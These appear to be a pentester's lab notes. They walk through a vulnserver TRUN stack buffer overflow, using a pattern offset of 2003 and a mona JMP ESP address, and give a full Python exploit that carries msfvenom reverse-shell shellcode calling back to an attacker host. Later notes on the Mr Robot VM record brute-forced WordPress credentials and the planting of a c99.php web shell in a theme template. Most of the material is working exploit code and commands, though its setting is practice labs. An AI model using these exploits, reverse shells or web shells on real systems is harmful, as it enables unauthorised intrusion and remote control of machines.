6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9
Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn
8Bn9Bo0Bo1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8
Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9B
s0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu
2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2
Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2
By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0Ca1Ca2Ca3Ca
4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc
5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5C
e6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8Cf9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg
8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9Ci0Ci1Ci2Ci3Ci4Ci5Ci6Ci7Ci8Ci9Cj0C
j1Cj2Cj3Cj4Cj5Cj6Cj7Cj8Cj9Ck0Ck1Ck2Ck3Ck4Ck5Ck6Ck7Ck8Ck9Cl0Cl1Cl2Cl3Cl
4Cl5Cl6Cl7Cl8Cl9Cm0Cm1Cm2Cm3Cm4Cm5Cm6Cm7Cm8Cm9Cn0Cn1Cn2Cn3C
n4Cn5Cn6Cn7Cn8Cn9Co0Co1Co2Co3Co4Co5Co6Co7Co8Co9Cp0Cp1Cp2Cp3Cp
4Cp5Cp6Cp7Cp8Cp9Cq0Cq1Cq2Cq3Cq4Cq5Cq6Cq7Cq8Cq9Cr0Cr1Cr2Cr3Cr4Cr
5Cr6Cr7Cr8Cr9Cs0Cs1Cs2Cs3Cs4Cs5Cs6Cs7Cs8Cs9Ct0Ct1Ct2Ct3Ct4Ct5Ct6Ct7C
t8Ct9Cu0Cu1Cu2Cu3Cu4Cu5Cu6Cu7Cu8Cu9Cv0Cv1Cv2Cv3Cv4Cv5Cv6Cv7Cv8C
v9Cw0Cw1Cw2Cw3Cw4Cw5Cw6Cw7Cw8Cw9Cx0Cx1Cx2Cx3Cx4Cx5Cx6Cx7Cx8
Cx9Cy0Cy1Cy2Cy3Cy4Cy5Cy6Cy7Cy8Cy9Cz0Cz1Cz2Cz3Cz4Cz5Cz6Cz7Cz8Cz9Da
0Da1Da2Da3Da4Da5Da6Da7Da8Da9Db0Db1Db2Db3Db4Db5Db6Db7Db8Db9D
c0Dc1Dc2Dc3Dc4Dc5Dc6Dc7Dc8Dc9Dd0Dd1Dd2Dd3Dd4Dd5Dd6Dd7Dd8Dd9D
e0De1De2De3De4De5De6De7De8De9Df0Df1Df2Df3Df4Df5Df6Df7Df8Df9Dg0D
g1Dg2Dg3Dg4Dg5Dg6Dg7Dg8Dg9Dh0Dh1Dh2Dh3Dh4Dh5Dh6Dh7Dh8Dh9Di0D
i1Di2Di3Di4Di5Di6Di7Di8Di9Dj0Dj1Dj2Dj3Dj4Dj5Dj6Dj7Dj8Dj9Dk0Dk1Dk2Dk3D
k4Dk5Dk6Dk7Dk8Dk9Dl0Dl1Dl2Dl3Dl4Dl5Dl6Dl7Dl8Dl9Dm0Dm1Dm2Dm3Dm4
Dm5Dm6Dm7Dm8Dm9Dn0Dn1Dn2Dn3Dn4Dn5Dn6Dn7Dn8Dn9Do0Do1Do2Do

## Page 476

3Do4Do5Do6Do7Do8Do9Dp0Dp1Dp2Dp3Dp4Dp5Dp6Dp7Dp8Dp9Dq0Dq1Dq2
Dq3Dq4Dq5Dq6Dq7Dq8Dq9Dr0Dr1Dr2Dr3Dr4Dr5Dr6Dr7Dr8Dr9Ds0Ds1Ds2Ds
3Ds4Ds5Ds6Ds7Ds8Ds9Dt0Dt1Dt2Dt3Dt4Dt5Dt6Dt7Dt8Dt9Du0Du1Du2Du3Du
4Du5Du6Du7Du8Du9Dv0Dv1Dv2Dv3Dv4Dv5Dv6Dv7Dv8Dv9Dw0Dw1Dw2Dw3
Dw4Dw5Dw6Dw7Dw8Dw9Dx0Dx1Dx2Dx3Dx4Dx5Dx6Dx7Dx8Dx9Dy0Dy1Dy2D
y3Dy4Dy5Dy6Dy7Dy8Dy9Dz0Dz1Dz2Dz3Dz4Dz5Dz6Dz7Dz8Dz9Ea0Ea1Ea2Ea3E
a4Ea5Ea6Ea7Ea8Ea9Eb0Eb1Eb2Eb3Eb4Eb5Eb6Eb7Eb8Eb9Ec0Ec1Ec2Ec3Ec4Ec5
Ec6Ec7Ec8Ec9Ed0Ed1Ed2Ed3Ed4Ed5Ed6Ed7Ed8Ed9Ee0Ee1Ee2Ee3Ee4Ee5Ee6E
e7Ee8Ee9Ef0Ef1Ef2Ef3Ef4Ef5Ef6Ef7Ef8Ef9Eg0Eg1Eg2Eg3Eg4Eg5Eg6Eg7Eg8Eg9E
h0Eh1Eh2Eh3Eh4Eh5Eh6Eh7Eh8Eh9Ei0Ei1Ei2Ei3Ei4Ei5Ei6Ei7Ei8Ei9Ej0Ej1Ej2Ej3
Ej4Ej5Ej6Ej7Ej8Ej9Ek0Ek1Ek2Ek3Ek4Ek5Ek6Ek7Ek8Ek9El0El1El2El3El4El5El6El7E
l8El9Em0Em1Em2Em3Em4Em5Em6Em7Em8Em9En0En1En2En3En4En5En6En7
En8En9Eo0Eo1Eo2Eo3Eo4Eo5Eo6Eo7Eo8Eo9Ep0Ep1Ep2Ep3Ep4Ep5Ep6Ep7Ep8
Ep9Eq0Eq1Eq2Eq3Eq4Eq5Eq6Eq7Eq8Eq9Er0Er1Er2Er3Er4Er5Er6Er7Er8Er9Es0E
s1Es2Es3Es4Es5Es6Es7Es8Es9Et0Et1Et2Et3Et4Et5Et6Et7Et8Et9Eu0Eu1Eu2Eu3E
u4Eu5Eu6Eu7Eu8Eu9Ev0Ev1Ev2Ev3Ev4Ev5Ev6Ev7Ev8Ev9Ew0Ew1Ew2Ew3Ew4E
w5Ew6Ew7Ew8Ew9Ex0Ex1Ex2Ex3Ex4Ex5Ex6Ex7Ex8Ex9Ey0Ey1Ey2Ey3Ey4Ey5Ey
6Ey7Ey8Ey9Ez0Ez1Ez2Ez3Ez4Ez5Ez6Ez7Ez8Ez9Fa0Fa1Fa2Fa3Fa4Fa5Fa6Fa7Fa8F
a9Fb0Fb1Fb2Fb3Fb4Fb5Fb6Fb7Fb8Fb9Fc0Fc1Fc2Fc3Fc4Fc5Fc6Fc7Fc8Fc9Fd0F
d1Fd2F'

buffer = "TRUN /.:/" + "junk"

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()

EIP 386F4337

/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 386F4337


root@kali:~/buffer/vulnserver# /usr/share/metasploit-
framework/tools/exploit/pattern_offset.rb -q 386F4337
[*] Exact match at offset 2003
root@kali:~/buffer/vulnserver#

## Page 477

//so the EIP is over writte n by B so we now control the B and the offset is
2003


buffer = "TRUN /.:/" + "A" * 2003 + "B" * 4 + "C" * 1993

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()

199


there is no bad characters but only "0x00"



//mona time : !mona jmp -r esp
// !mona jmp -r esp –cpb '\x00\x0a\x0d     -- > will provide us jmp with the bad
charc

625011AF FFE4           JMP ESP


"\xaf\x11\x50\x62"

!mona jmp -r esp –cpb '\x00\x0a\x0d


#!/usr/bin/python

import socket
import os
import sys

host="192.168.110.138"
port=9999

shellcode = (

## Page 478

"\xb8\xc7\x3a\x1c\x87\xd9\xc5\xd9\x74\x24\xf4\x5b\x2b\xc9\xb1"
"\x52\x31\x43\x12\x03\x43\x12\x83\x2c\xc6\xfe\x72\x4e\xdf\x7d"
"\x7c\xae\x20\xe2\xf4\x4b\x11\x22\x62\x18\x02\x92\xe0\x4c\xaf"
"\x59\xa4\x64\x24\x2f\x61\x8b\x8d\x9a\x57\xa2\x0e\xb6\xa4\xa5"
"\x8c\xc5\xf8\x05\xac\x05\x0d\x44\xe9\x78\xfc\x14\xa2\xf7\x53"
"\x88\xc7\x42\x68\x23\x9b\x43\xe8\xd0\x6c\x65\xd9\x47\xe6\x3c"
"\xf9\x66\x2b\x35\xb0\x70\x28\x70\x0a\x0b\x9a\x0e\x8d\xdd\xd2"
"\xef\x22\x20\xdb\x1d\x3a\x65\xdc\xfd\x49\x9f\x1e\x83\x49\x64"
"\x5c\x5f\xdf\x7e\xc6\x14\x47\x5a\xf6\xf9\x1e\x29\xf4\xb6\x55"
"\x75\x19\x48\xb9\x0e\x25\xc1\x3c\xc0\xaf\x91\x1a\xc4\xf4\x42"
"\x02\x5d\x51\x24\x3b\xbd\x3a\x99\x99\xb6\xd7\xce\x93\x95\xbf"
"\x23\x9e\x25\x40\x2c\xa9\x56\x72\xf3\x01\xf0\x3e\x7c\x8c\x07"
"\x40\x57\x68\x97\xbf\x58\x89\xbe\x7b\x0c\xd9\xa8\xaa\x2d\xb2"
"\x28\x52\xf8\x15\x78\xfc\x53\xd6\x28\xbc\x03\xbe\x22\x33\x7b"
"\xde\x4d\x99\x14\x75\xb4\x4a\xdb\x22\xd8\x0c\xb3\x30\x24\x10"
"\xff\xbc\xc2\x78\xef\xe8\x5d\x15\x96\xb0\x15\x84\x57\x6f\x50"
"\x86\xdc\x9c\xa5\x49\x15\xe8\xb5\x3e\xd5\xa7\xe7\xe9\xea\x1d"
"\x8f\x76\x78\xfa\x4f\xf0\x61\x55\x18\x55\x57\xac\xcc\x4b\xce"
"\x06\xf2\x91\x96\x61\xb6\x4d\x6b\x6f\x37\x03\xd7\x4b\x27\xdd"
"\xd8\xd7\x13\xb1\x8e\x81\xcd\x77\x79\x60\xa7\x21\xd6\x2a\x2f"
"\xb7\x14\xed\x29\xb8\x70\x9b\xd5\x09\x2d\xda\xea\xa6\xb9\xea"
"\x93\xda\x59\x14\x4e\x5f\x79\xf7\x5a\xaa\x12\xae\x0f\x17\x7f"
"\x51\xfa\x54\x86\xd2\x0e\x25\x7d\xca\x7b\x20\x39\x4c\x90\x58"
"\x52\x39\x96\xcf\x53\x68")


buffer = "TRUN /.:/" + "A" * 2003 + "\xaf\x11\x50\x62" + "\x90" * 30 +
shellcode


#buffer = "TRUN /.:/" + "A" * 2003 + "B" * 4 + "C" * 1993

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()



//ref commands used

## Page 479

/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 4000

"\x00"



msfvenom -p windows/shell_reverse_tcp LHOST=192.168.110.134
LPORT=443 EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "\x00"




MR Robots
Saturday, June 2, 2018
9:00 PM


It is running on wordpress 4.3.16

http://192.168.110.139/wp-links-opml.php

Username : elliot
password : ER28-0652

The use of the robots relieved a dictionary that contain a wordlist which was
used against the login page of the WP-admin. The login page cracked after
about 4 hours :

The use of the plugins to get shell did not work as the plugin was not
accessible.


The use of the templates to upload an c99.php , we cleared the "404.php" and
filled it with the code of the c99.php. Then accessed it via :
http://192.168.110.139/wp-content/themes/twentyfifteen/404.php?

## Page 480

The use of any ".php" can be used to give us a web shell back .


Editing the "conetent-link.php"
